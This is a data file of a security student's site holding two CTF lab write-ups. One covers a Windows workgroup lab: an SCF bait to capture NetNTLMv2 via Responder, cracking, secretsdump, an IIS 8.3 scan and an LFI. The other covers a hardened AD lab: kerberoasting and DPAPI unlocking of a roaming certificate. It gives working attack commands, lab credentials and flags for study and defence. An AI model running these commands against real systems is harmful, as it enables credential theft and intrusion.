# English content for lwa7ch.github.io writeups.

SEC = {
    "slug": "secdojo-windows-lab",
    "shots": "secdojo",
    "platform": "SecDojo",
    "difficulty": "Medium",
    "status": None,
    "date": "2026-12-02",
    "duration": "~2 h",
    "tags": ["smb", "ntlm", "scf", "responder", "iis", "8.3", "lfi"],
    "title": "Two boxes, no domain: from an SCF bait to a blind LFI",
    "subtitle": "Windows Server 2012 R2, workgroup, guest-writable share, and an IIS app nobody links to. The winning chain is six small leaks stacked, not one exploit.",
    "readtime": "14 min",
    "intro": [
        "The lab hands you two Windows Server 2012 R2 machines over an OpenVPN profile and nothing else. tom at 10.8.0.100, marphaloush at 10.8.0.101. My first mistake was reading \"Windows lab\" as \"Active Directory lab\": I spent the opening minutes hunting for a DC, SPNs, a domain. The port scan had already answered that. No 88, no 389, no 464. Two standalone servers in a workgroup, each with its own local SAM. Once I accepted what the fingerprint was telling me, the lab fell in under two hours.",
        "This is the full path with the real outputs, rendered exactly as they appeared. The dead ends are in here too, because on this box they carry half the lesson: nearly every classic Windows attack is dead by design, and the chain that works is built out of small leaks chained together.",
    ],
    "path": ["guest SMB", "writable share", ".scf bait", "NetNTLMv2", "rockyou", "WinRM", "flag 1", "IIS 8.3", "files.aspx", "file read", "flag 2"],
    "sections": [
        {
            "id": "vpn", "title": "Get the tunnel up first",
            "p": [
                "Boring step, non-negotiable. Everything after it assumes 10.8.0.3 on tun0, and the VPN address changes when the session restarts, which matters later when a bait file hardcodes my address into a UNC path.",
                "A ping sweep finds the gateway, the two targets and me. Nothing else is alive.",
            ],
            "img": ["01-vpn.png"], "cap": "Tunnel up, both targets answering. The profile is certificate-based, no user/password.",
            "box": {"type": "note", "title": "Rule I keep re-learning",
                    "text": "Verify the tunnel before touching any tool. An OpenVPN log that never prints 'Initialization Sequence Completed' means every result after it is a lie you collected carefully."},
        },
        {
            "id": "recon", "title": "What the ports say",
            "p": [
                "Top-1000 on both boxes. tom speaks SMB, WinRM and RDP. marphaloush adds IIS 8.5 on port 80. Neither exposes 88 or 389, so no KDC, no LDAP, and no ntds.dit to dream about. From here on, everything is local accounts and local secrets.",
            ],
            "img": ["02-sweep.png", "03-nmap-tom.png", "04-nmap-101.png"],
            "cap": "Sweep, then service detection on each target. Two 2012 R2 build 9600, one with a web face.",
        },
        {
            "id": "smb", "title": "The handshake that decided everything",
            "p": [
                "netexec with an empty username is the fastest personality test for a Windows box. tom: null sessions allowed, Guest enabled, signing off, SMBv1 on. marphaloush: anonymous refused outright, Guest disabled.",
                "That one line of difference is the whole branching of the lab. tom becomes the capture target, because a box that talks to anonymous users can be fed a bait. 101 has to be attacked through its web face or not at all.",
            ],
            "img": ["05-nxc-fingerprint.png"], "cap": "tom accepts the empty session (Null Auth: True), 101 answers STATUS_ACCESS_DENIED.",
        },
        {
            "id": "shares", "title": "Guest can write",
            "p": [
                "Three custom shares on tom: compta, deepwin, orga, all READ,WRITE for the guest session. The rest is the standard admin and IPC set. When an anonymous session can drop files into a share that a scheduled task crawls as Administrator, the SCF attack is already on the table.",
                "The share also held a file_backup.zip with a file.scf inside pointing at a dead IP, plus bait files left by a previous session. The zip is effectively the lab showing you the attack it wants. The mechanism only becomes visible with admin access: a task named pocSMB runs every 60 seconds as Administrator, parses every .scf in C:\\compta, and reads the IconFile UNC three times in a row. A faithful simulation of a user opening a shared folder.",
            ],
            "img": ["06-nxc-shares.png", "07-smbclient-loot.png"],
            "cap": "Top: the shares a guest session sees. Bottom: the loot that explains the lab's mechanics.",
        },
        {
            "id": "bait", "title": "The bait, byte by byte",
            "p": [
                "An SCF file needs exact bytes: CRLF line endings and a UNC path with exactly two backslashes. My first attempt put four backslashes in the file, because printf eats half of what you type. A UNC path with four backslashes is invalid and Windows never authenticates against it, and the failure mode is total silence.",
            ],
            "cmd": r"""printf '[Shell]\r\nCommand=2\r\nIconFile=\\\\10.8.0.3\\share\icon.ico\r\n[Taskbar]\r\nCommand=ToggleDesktop\r\n' > bait.scf""",
            "img": ["08-bait-scf.png"], "cap": "The 0d0a at each line end and the 5c5c before the IP are the whole trick.",
            "box": {"type": "warn", "title": "xxd before upload, always",
                    "text": "The cost of skipping the hexdump here was twenty minutes of a perfectly healthy Responder with nothing to catch. The bytes were wrong and nothing complains."},
        },
        {
            "id": "responder", "title": "Responder and its two traps",
            "p": [
                "Two things bit me. First, -w and -P together kill the process at startup: the WPAD server and the proxy-auth server conflict. Second, stdout redirected to a file stays buffered, so the log reads 0 bytes while the captures pile up in /usr/share/responder/logs/. Trust the session logs, not your redirect.",
                "Within 90 seconds of the bait landing, the log holds a NetNTLMv2 challenge-response for WIN-8EHFSR9B2UL\\Administrator.",
            ],
            "img": ["09-responder.png"], "cap": "The capture. The hash line is exactly what john --format=netntlmv2 wants.",
            "box": {"type": "note", "title": "Why no LLMNR poisoning here",
                    "text": "A tun VPN routes unicast packets only; it does not carry the L2 broadcasts that LLMNR and NBT-NS live on. The only capture path on this lab is a UNC path with your IP hardcoded. If you are waiting for poison on a tun interface, stop waiting."},
        },
        {
            "id": "crack", "title": "Strip the junk, then three seconds of john",
            "p": [
                "Responder logs are full of ANSI color codes and CR characters. Feed them to john as-is and it prints 'No password hashes loaded' with no further explanation, which is a genuinely hostile error message. Strip the control characters, extract the hash line, dedupe, then rockyou does the rest.",
            ],
            "cmd": r"""sudo cat /usr/share/responder/logs/SMB-NTLMv2-SSP-10.8.0.100.txt \
  | tr -d '\r' \
  | sed 's/\x1b\[[0-9;]*m//g' \
  | grep -oP 'Hash\s+:\s+\K.*' \
  | sort -u > h.txt
john --wordlist=/usr/share/wordlists/rockyou.txt --format=netntlmv2 h.txt""",
            "img": ["10-hash-extract.png", "11-john.png"], "cap": "Left: the extraction pipeline. Right: the result.",
            "box": {"type": "note", "title": "Three seconds",
                    "text": "P@ssw0rd. Whatever else this lab teaches about chains and oracles, the first domino is a password policy problem. It usually is."},
        },
        {
            "id": "flag1", "title": "WinRM, Pwn3d!, flag 1",
            "p": [
                "netexec prints (Pwn3d!) when the account authenticates over WinRM with administrative rights, which also means ADMIN$ and C$ are reachable. One command reads proof.txt off the desktop.",
            ],
            "img": ["12-winrm-flag1.png"], "cap": "The (Pwn3d!) marker and the first proof.",
            "flag": "flag_5f7f3df4_cd68_4e78_a313_1f26b24e9d29",
        },
        {
            "id": "post", "title": "What the box hands you after that",
            "p": [
                "secretsdump starts RemoteRegistry remotely and pulls the local SAM, the LSA secrets and the DPAPI keys. The SAM holds Administrator (RID 500) and a local account LDAM whose NT hash survives rockyou and rockyou-with-Best64, both of which I ran to be sure. The LSA secrets contain a service password, ROOT#123, that works nowhere else, which I also verified the hard way on 101.",
                "My favorite artifact of the whole lab: a file named C:\\Program, 3.9 KB, sitting in the root of the drive. It is the log of an OpenVPN provisioning crash, a --log \"C:\\Program Files\\...\" argument that split on the space. It leaks the VPN server's internal IP and the topology. Broken configurations are intelligence.",
            ],
            "img": ["13-secretsdump.png"], "cap": "SAM, LSA secrets (DefaultPassword: ROOT#123), DPAPI system keys.",
        },
        {
            "id": "refus", "title": "marphaloush: the map of refusals",
            "p": [
                "I threw everything tom had given me at the second box and got a clean, informative 'no' each time. Anonymous: STATUS_ACCESS_DENIED. Guest: STATUS_ACCOUNT_DISABLED. The Administrator password from tom: STATUS_LOGON_FAILURE. Status codes are answers; collect them instead of guessing.",
                "EternalBlue looked alive on paper, SMBv1 present, signing off, 2012 R2 build, and still died, because the module needs an anonymous SMBv1 session and an IPC$ tree, and 101 refuses both. Metasploit calling the target 'not vulnerable' in that situation is not a verdict about patch level. It is a statement that the check could not run. A scanner that cannot authenticate has no opinion.",
                "The NTLM relay from tom to 101 was equally dead, and I confirmed it rather than assumed it: a relay needs the target to hold an account with the same name and the same NT hash. In a workgroup the SAMs are independent, so the Administrator on 101 has a different password, and the machine account WIN-0CHLK1AJTI8$ exists in no local SAM at all. Signing being off changes nothing.",
                "tom has a second NIC on 176.16.183.142/24, and ARP shows a neighbor at .143, but every connection toward it times out from either box: inter-VM firewall. The VPN is the only road to 101.",
            ],
            "img": ["14-refus-101.png"], "cap": "Every refusal, with its exact status code. EternalBlue aborts on the anonymous session it needs.",
        },
        {
            "id": "shortname", "title": "The 8.3 oracle",
            "p": [
                "The web surface of 101 is almost nothing: one IIS 8.5 site that returns a catch-all 200 for every Host header, and one odd /W3SVC2 folder that 401s. That folder name is an IIS site ID, which is already a leak about how the box was built.",
                "The IIS ShortName Scanner turns NTFS 8.3 short names into an oracle: OPTIONS requests carrying the magic suffix /~1/.rem answer measurably differently when a matching short name exists, even behind the 401. Two rules on this lab: never go above 5 threads through the VPN, because 20 threads once got my tunnel killed server-side, and trust the scanner's method, not manual GETs with *~1*, which the managed pipeline rejects with a 400.",
            ],
            "cmd": r"""java -jar iis_shortname_scanner.jar 0 2 "http://10.8.0.101/"   # 0=quiet 2=threads""",
            "img": ["15-shortname.png"], "cap": "Vulnerable, and three short names come out: DOWNLO~1.ASP, FILES~1.ASP, WEB~1.CON.",
            "box": {"type": "note", "title": "The .ASP extension is a lie",
                    "text": "8.3 names truncate the extension to three characters. .ASP can be .asp or .aspx. On a 2012 R2 without the classic ASP handler, .asp 404s and .aspx executes. Test the long names both ways before concluding anything."},
        },
        {
            "id": "lfi", "title": "Marpha reads any file you name",
            "p": [
                "files.aspx and download.aspx belong to a small app titled Marpha. WebForms, so every POST carries __VIEWSTATE, __VIEWSTATEGENERATOR and __EVENTVALIDATION, scraped fresh from the GET each time. The input field is a filename, and the backend passes it to File.ReadAllLines without a filter in sight.",
                "The error messages are the map. '..\\web.config' answers \"Could not find file 'c:\\windows\\system32\\web.config'\", which tells you the process cwd is system32 and that traversal is not blocked in any way. Relative paths climb, absolute paths work, and the Desktop proof.txt is one POST away.",
            ],
            "cmd": r"""python3 read.py download.aspx 'C:\Users\Administrator\Desktop\proof.txt'""",
            "img": ["16-aspx-discovery.png", "17-lfi-flag2.png"], "cap": "Left: the .aspx long names answer 200 where .asp 404s. Right: the second proof, printed after </html>.",
            "flag": "flag_019127a3_3926_4894_bfbb_ac36f494ff5b",
            "box": {"type": "warn", "title": "The flag is not in the form",
                    "text": "The file content is written by a final Response.Write, after the closing </html> tag, not inside the form block. If you parse only the form you will decide the app is broken and move on. I nearly did."},
        },
        {
            "id": "deadends", "title": "Dead ends, priced",
            "p": [
                "Each row is a refusal with a reason. A dead end without a reason is just wasted time you are about to waste again.",
            ],
            "table": [
                ["Password reuse tom to 101", "STATUS_LOGON_FAILURE", "workgroup SAMs are independent"],
                ["Spray 7 users x 16 passwords", "0 hits", "lockout off, but strong local passwords on 101"],
                ["EternalBlue", "aborted", "anonymous SMB session and IPC$ both refused"],
                ["nmap smb-vuln-ms17-010", "silent", "the check also needs a session"],
                ["PetitPotam / PrinterBug coercion", "not attempted", "captures the machine account: not crackable, not relatable in workgroup"],
                ["LLMNR / NBT-NS poisoning", "no traffic", "tun carries unicast only"],
                ["Host headers / vhosts", "catch-all 200", "one real site on :80"],
                ["GET on short names / web.config", "404", "requestFiltering and the static handler block 8.3 in GET"],
                ["Crack the LDAM NT hash", "0 hits", "rockyou and Best64 insufficient, generated password"],
            ],
        },
        {
            "id": "defense", "title": "If I were the defender",
            "p": [
                "Every link in the chain has a boring fix, and none of them involve buying anything:",
            ],
            "list": [
                "Disable the Guest account and null sessions; take Everyone-write off every share.",
                "Require SMB signing everywhere; block outbound 445/139 from workstations so UNC baits have nowhere to go.",
                "Audit scheduled tasks that crawl shares with privileged accounts.",
                "fsutil 8dot3name set 1 and purge existing short names; block the ~ sequence in requestFiltering.",
                "customErrors On: the 'Could not find file' messages drew the entire attack map.",
                "Whitelist file reads server-side; never pass a user path to File.ReadAllLines.",
                "Retire 2012 R2 and SMBv1.",
            ],
        },
    ],
}

HAN = {
    "slug": "htb-handler",
    "shots": "handler",
    "platform": "HackTheBox",
    "difficulty": "Insane",
    "status": ("wip", "in progress"),
    "date": "2026-11-22",
    "duration": "2 days",
    "tags": ["active directory", "kerberos", "adcs", "dpapi", "credential roaming", "hmailserver"],
    "title": "Handler: an insane AD lab that switches off the whole playbook",
    "subtitle": "One external auditor credential, a domain hardened against every standard edge, and a CA certificate sleeping inside LDAP. Flags still pending: this is the hunt as it stands.",
    "readtime": "18 min",
    "intro": [
        "Handler is an insane-tier Active Directory lab and this is not a victory lap. At the time of publishing I hold deep internal access to htb-airways.htb and zero flags. I am publishing anyway, for two reasons: the lab is a masterclass in taking the usual AD playbook and disabling every single move in it, and writing the state down is how the next session starts fast.",
        "You begin as an external auditor, ext.dmalik, with one given credential. The domain has NTLM disabled in both directions, LDAP signing and channel binding on, SMB signing on, LLMNR off, no delegation, no gMSA, no LAPS, no trusts. BloodHound comes back with zero abusable edges for anything I hold. Whatever the intended path is, it is not a graph edge.",
    ],
    "path": ["box VPN", "inner VPN (Jake-PC01)", "192.168.37.0/24", "kerberos-only auditor", "roaming cert in LDAP", "flags pending"],
    "sections": [
        {
            "id": "fingerprint", "title": "Four ports, one of them is a trap",
            "p": [
                "From the outside the box exposes exactly four ports: 135, 445, 593 and 8443. Port 8443 looks like HTTPS and is not: the TLS handshake dies mid-stream because it is OpenVPN over TCP. The box IP rotates on every reset, .95.17 through .106.72 across my sessions, so each run starts by rewriting the profile against the current address.",
            ],
            "img": ["01-box-fingerprint.png"], "cap": "The complete outer fingerprint. The 8443 'broken TLS' is the expected signature of OpenVPN.",
        },
        {
            "id": "vpnlayers", "title": "Two VPNs deep",
            "p": [
                "The inner network needs the Dmalik-PC01 profile from the lab zip. It embeds a client certificate for Jake-PC01 issued by the lab's VPN CA, and it lands you at 10.8.0.2 with a route into 192.168.37.0/24: DC01 at .1, SRV01 at .2, SRV02 at .3. Jake-PC01 is a machine identity with no AD trust behind it, which becomes relevant later when the web vhosts refuse it.",
                "Two OpenVPN traps each cost me a restart. The pushed IPv6 configuration kills the daemon in this sandboxed environment, so the --pull-filter ignore lines on route-ipv6 and ifconfig-ipv6 are not optional. And a pkill matching your own command line takes your shell with it; the [o]penvpn bracket trick exists for a reason.",
            ],
            "cmd": r"""sed 's/vpn\.htb-airways\.htb/<BOX_IP>/g' Dmalik-PC01.ovpn > airways-current.ovpn
sudo openvpn --config airways-current.ovpn --daemon""",
            "img": ["02-vpn-layers.png"], "cap": "The inner tunnel hands out tun1 and the 192.168.37.0/24 route.",
        },
        {
            "id": "clock", "title": "The DC that lives in the future",
            "p": [
                "The DC clock runs fast and keeps drifting, roughly five minutes every forty-five. Kerberos tolerates five minutes of skew and no more, so clock sync becomes a ritual before every batch: read rootDSE currentTime over LDAP, compute the offset, shift the local clock, and remember how to put it back.",
                "faketime and LD_PRELOAD cannot save you here. python3.13 on this Kali carries a file capability, and secure-exec strips LD_PRELOAD for capability-marked binaries. System clock it is, and it is reversible.",
            ],
            "img": ["03-clock.png"], "cap": "offset 309 seconds at this measurement; observed up to +3692 s.",
        },
        {
            "id": "kerberos", "title": "Kerberos or nothing",
            "p": [
                "The hardening GPO disables NTLM domain-wide, forces LDAP signing with channel binding, and requires SMB signing. Every tool runs with -k and a ticket cache. Impacket tools that resolve hostnames over SMB need -dc-host passed explicitly, or they die with a confusing 'NTLM is disabled' error.",
                "One trap took real time to pin down: gssapi-based tools ignore KRB5CCNAME completely on this host, for the same secure-exec reason as above. Copying the ccache to /tmp/krb5cc_$(id -u), the default path, is what finally made ldap3 and curl see the ticket.",
            ],
            "cmd": r"""export KRB5_CONFIG=krb5.conf
impacket-getTGT 'HTB-AIRWAYS.HTB/ext.dmalik:HTB-AirwaysAudit2026!' -dc-ip 192.168.37.1
cp ext.dmalik.ccache /tmp/krb5cc_$(id -u)
nxc smb dc01.htb-airways.htb -k --use-kcache""",
            "img": ["04-tgt.png"], "cap": "The auditor TGT works. Note the Server 2025 DC.",
        },
        {
            "id": "surface", "title": "The real surface, once inside",
            "p": [
                "A full port scan of DC01 pays for itself many times over: nineteen open ports, including 587, an hMailServer submission endpoint with AD-integrated authentication, and 8443 again, a second OpenVPN endpoint living on the DC itself. Hidden services like these only appear with -p-, and that second VPN endpoint is almost certainly the intended pivot.",
            ],
            "img": ["05-nmap-dc01.png"], "cap": "DC01's full surface. 587 hMailServer and 8443 OpenVPN are the two that matter.",
            "box": {"type": "note", "title": "SRV01 and SRV02",
                    "text": ".2 is a 2022 server with 445/3389/5985; .3 is a 2019 server with 445/1433/5985, the MSSQL host whose SPN we kerberoast. Neither gave the auditor account a single working login."},
        },
        {
            "id": "kerberoast", "title": "Kerberoast: one SPN, no RC4",
            "p": [
                "Exactly one service account is kerberoastable: svc_sql, holding the MSSQL SPN for SRV02. The KDC refuses RC4, so the ticket comes back AES256 only, and CPU cracking is not a plan, it is a way to burn a laptop. AS-REP roast returns nobody. No gMSA, no delegation anywhere. This lab has genuinely thought about the standard ladder.",
            ],
            "cmd": r"""impacket-GetUserSPNs -k -no-pass -dc-host dc01.htb-airways.htb \
  'HTB-AIRWAYS.HTB/ext.dmalik' -request -outputfile kerberoast.txt""",
            "img": ["06-kerberoast.png"], "cap": "One line out of GetUserSPNs. AES256 ($krb5tgs$18) only.",
        },
        {
            "id": "bloodhound", "title": "BloodHound says no",
            "p": [
                "The collection runs clean over LDAPS after the LDAP-signing refusal, which is itself a finding. Sixty-six users, seventy-eight groups, four GPOs, three computers, zero trusts. And for every principal I hold, ext.dmalik, External-Audit, the audit and helpdesk and all-staff groups, exactly zero abusable ACEs.",
                "When the graph comes back empty on a hardened domain, that is information, not failure. It means the path lives outside the ACL graph, in data, in services, in certificates. That realization is where this hunt actually started.",
            ],
            "img": ["07-bloodhound.png"], "cap": "66 users, 0 trusts, and not one abusable edge for the auditor.",
        },
        {
            "id": "users", "title": "Reading the directory",
            "p": [
                "With LDAP read access the directory tells the story of the org: departments, an internal audit team, service accounts, and one pair that jumps out once you know what to look for, w.zhang and w.zhang.adm. The ext.dmalik object is exactly what the flavor text promised: an external auditor from a partner firm, member of a single group, no admincount, nothing else.",
            ],
            "img": ["08-ldap-users.png"], "cap": "The auditor's own record: one group, no privileges, IT Audit Specialist.",
        },
        {
            "id": "roaming", "title": "Credential roaming, the point of the lab",
            "p": [
                "w.zhang's object carries msPKIDPAPIMasterKeys and msPKIAccountCredentials. That is Windows credential roaming, and it means a CA-issued certificate and its private key are stored in the directory itself, the key sealed with DPAPI under w.zhang's password. The certificate is CN=webmail-access, Client Authentication EKU, issued by the domain CA, and its name matches the Webmail-ClientAuth template pattern. webmail is one of the walled vhosts on the DC.",
                "This is the box's whole theme in one attribute. The certificate sits in LDAP where any authenticated reader can pull it. The private key is the locked half, and everything else in the lab is scaffolding around getting it open.",
            ],
            "cmd": r"""python3 ldapq.py '(&(objectClass=user)(sAMAccountName=w.zhang))' msPKIAccountCredentials msPKIDPAPIMasterKeys""",
            "img": ["09-roaming.png"], "cap": "The roaming attributes: webmail-access certificate plus DPAPI-sealed key material.",
        },
        {
            "id": "dpapi", "title": "DPAPI: rebuild, verify, and stop",
            "p": [
                "The masterkey blob rebuilds cleanly: 740 bytes extracted from the attribute, parsing without complaint, and DPAPImk2john produces a $DPAPImk hash whose salt regenerates identically on a second run, which proves the rebuild is byte-correct. And then reality arrives: decrypting the sealed keys needs w.zhang's password or the domain DPAPI backup key, and this VM cracks at 760 candidates per second, which puts rockyou at roughly five hours per pass. Dead end, declared in writing, so future-me does not grind it again.",
            ],
            "img": ["10-dpapimk.png"], "cap": "The $DPAPImk hash, self-verifying through its salt.",
            "box": {"type": "note", "title": "The discipline that matters on insane labs",
                    "text": "Write the dead ends down with their reason. 'Cracking is slow' is not a reason. '760 cand/s on mode 15300, rockyou at ~5 h per hash, no evidence a themed service account uses a dictionary word' is a reason you can act on later."},
        },
        {
            "id": "unlock", "title": "The password that unlocks everything",
            "p": [
                "The dead end above was honest for the hunt, but it did not survive the week: the password for w.zhang turned out to be HelloKitty. I did not crack it — no wordlist run at 760 candidates per second was ever going to reach a string like that on time — it came from the operator, and the right response to a dead end is to keep it documented so the moment the missing fact arrives, you know exactly what it opens.",
                "One line of pypykatz takes the SID, the password and the rebuilt masterkey file, derives the SHA prekeys, and unwraps the masterkey in half a second. The 64-byte key it prints is the DPAPI domain for everything w.zhang ever sealed.",
            ],
            "cmd": "python3 -c '\nfrom pypykatz.dpapi.dpapi import DPAPI\nd = DPAPI()\nd.get_prekeys_from_password(\n    \"S-1-5-21-2807179013-311950797-2107105437-5626\",\n    password=\"HelloKitty\")\nmks, _ = d.decrypt_masterkey_file(\"mk_wzhang.bin\")\nprint(\"decrypted:\", mks)'",
            "img": ["14-dpapi-unlock.png"],
            "cap": "masterkey_decrypted= True — the GUID matches the one sealed in LDAP, byte for byte.",
        },
        {
            "id": "blobs", "title": "What was sleeping in LDAP",
            "p": [
                "With the masterkey key, the three msPKIAccountCredentials blobs crack open, and they are exactly what the whole lab was guarding. The first value holds a DPAPI blob labeled CryptoAPI Private Key, 1348 bytes of cleartext that starts with the RSA2 magic — a raw RSA-2048 private key blob, the classic CryptoAPI container format — followed by a separate Export Flag blob. The second holds Private Key Properties and the key material for the CNG container. The third is the CNG container proper.",
                "The harness script that automates this end to end is twenty lines of dpapick3: parse the masterkey file, decrypt with the SID and password, scan every roaming source for the DPAPI provider GUID, decrypt each blob, and flag anything containing RSA key material. The certificate itself, CN=webmail-access with the Client Authentication EKU, pairs with this key: together they are a PFX, and a PFX is a client certificate you can present.",
            ],
            "cmd": "python3 decrypt_roaming.py 'HelloKitty'",
            "img": ["15-roaming-blobs.png"],
            "cap": "The blobs, opened. Everything sealed under GUID 3a9ec83a belongs to the webmail-access key.",
            "box": {"type": "note", "title": "Why this design is the whole lab",
                    "text": "There is no password to spray, no hash to relay, no ticket to forge on this box: the identity is the key pair itself. DPAPI sealed under the user's password is the only road that key ever takes out of the machine. The chain is the directory telling you, quietly, who holds the door key — if you can pay the DPAPI toll."},
        },
        {
            "id": "smtp", "title": "The mail door",
            "p": [
                "DC01:587 runs hMailServer with AD-integrated SMTP AUTH, and the auditor credential authenticates cleanly. Only 587 is exposed, the classic mail ports are all filtered, and the webmail front-end sits behind the 403 wall, so this is the one service where I am a fully authenticated user with a real session. Mail is also where a certificate named webmail-access wants to be used.",
            ],
            "img": ["11-smtp.png"], "cap": "250 DC01, AUTH LOGIN, SMTP AUTH SUCCESS as ext.dmalik.",
        },
        {
            "id": "adcs", "title": "ADCS: 35 templates, no ESC",
            "p": [
                "certipy maps thirty-five templates. The three that matter: HTBA-SmartcardLogon (Smartcard Logon plus Client Authentication, exportable, no security extension) with enrollment rights for w.zhang.adm only; Webmail-ClientAuth (ESS true, Client Authentication) for Domain Admins only; and User, which Domain Users can enroll but with an EFS-only EKU that authenticates nothing. Web enrollment is disabled and ManageCA belongs to Administrators. None of ESC1 through ESC17 applies to anything I hold.",
                "The template layout reads like the lab's endgame drawn in advance: w.zhang.adm is the only account that can mint the smartcard certificate, so whatever turns w.zhang into w.zhang.adm is the actual puzzle.",
            ],
            "cmd": r"""certipy-ad find -k -no-pass -dc-host dc01.htb-airways.htb -dc-ip 192.168.37.1 -stdout""",
            "img": ["12-adcs.png"], "cap": "The enrollment rights are the map: w.zhang.adm holds the smartcard door.",
        },
        {
            "id": "wall", "title": "The 403 wall",
            "p": [
                "Every vhost on DC01, webmail, chat, geo, sts, certauth.sts, returns 403 on every path, including random probe paths, which makes it a site-level authorization rule rather than missing content. There is no HTTP SPN in the domain, so Kerberos SSO over HTTP is off the table, and the Jake-PC01 VPN certificate does not satisfy the wall either. Port 80 answers 500 at the root and 404 everywhere else.",
                "A 403 that never varies is a locked door with a name plate. certauth.sts is the plate: something on the other side authenticates clients by certificate, and the roaming certificate in LDAP is shaped exactly like the key.",
            ],
            "img": ["13-web-403.png"], "cap": "Uniform 403 across all vhosts: a wall, not a 404.",
        },
        {
            "id": "deadends", "title": "Dead ends, priced",
            "p": [
                "Confirmed and closed, so nobody regrinds them, including me:",
            ],
            "table": [
                ["Password spray of the given password (53 users)", "only ext.dmalik", "by design"],
                ["WinRM as auditor on all three hosts", "credentials rejected", "the audit account is not management material"],
                ["MSSQL login as auditor", "refused", "only svc_sql is a SQL login"],
                ["ACL / BloodHound paths", "0 abusable ACEs", "hardened graph, verified twice"],
                ["Delegation, gMSA, LAPS, trusts", "none exist", "checked, absent by design"],
                ["ADCS ESC1-ESC17", "no applicable path", "template rights are w.zhang.adm / DA only"],
                ["SYSVOL cpasswords and scripts", "none", "audited, clean"],
                ["Web fuzz, Kerberos SSO, Jake-cert mTLS", "403 wall", "site-level authorization"],
                ["Cracking svc_sql AES256 or the DPAPImk", "dead", "resolved after the fact: operator supplied the password"],
            ],
        },
        {
            "id": "chain", "title": "The chain, reconstructed end to end",
            "p": [
                "With the private key out of DPAPI, the intended path is no longer a guess, it is a queue of steps: pair CN=webmail-access with its recovered key into a PFX, present it to the certificate-gated front-end (certauth.sts is the plate on that 403 wall, and the wall never varied because it was never checking passwords), and walk in as w.zhang. The mailbox is where w.zhang becomes w.zhang.adm — the only account with enrollment rights on HTBA-SmartcardLogon, the template that mints a smartcard certificate for domain logon. Smartcard logon closes the loop to domain admin. The alternates planted in the directory, b.miller with DnsAdmins for a DC SYSTEM path, and svc_wic with SeRelabelPrivilege from a GPO, are the decoys you are supposed to waste an afternoon on.",
                "The hunt ran out of lab before it ran out of path: instance rotation killed the tunnel with the PFX half-assembled. Both flags below stay redacted on purpose — the chain to them is documented, earning them is left as an exercise on a fresh instance.",
            ],
            "flag": "user.txt / root.txt — REDACTED",
        },
    ],
}

HOME = {
    "kicker": "Hamza El Mourabit — offensive security engineering student",
    "tagline": "AD lab writeups",
    "term": [
        "lwa7ch@kali:~$ whoami",
        "offensive security researcher. I hunt AD labs and publish",
        "everything: real command outputs, timings, dead ends, and",
        "the exact bytes that made each chain work.",
        "lwa7ch@kali:~$ ls writeups/",
    ],
    "now_label": "currently hunting",
    "now_text": "HTB lab sweep — every free machine, API-first, full writeups as they fall",
    "stats": "3 labs · 39 terminal captures · EN / FR / AR",
    "cta_label": "read the latest hunt",
    "spoiler": "Heads up: these writeups contain full solutions, flags and lab credentials. All targets are legal CTF lab platforms.",
    "foot_note": "Terminal captures rendered with pyclishot. Site hand-built, no framework.",
    "w1_desc": "A workgroup of two standalone 2012 R2 boxes where every classic Windows attack is dead by design. Guest-writable share, SCF bait, a three-second crack, then an 8.3 oracle into a blind file read.",
    "w2_desc": "Insane-tier hardened domain: NTLM off, zero graph edges, and a client certificate sleeping inside LDAP behind DPAPI. Hunt documented as it stands — with the full intended chain reconstructed end to end.",
}
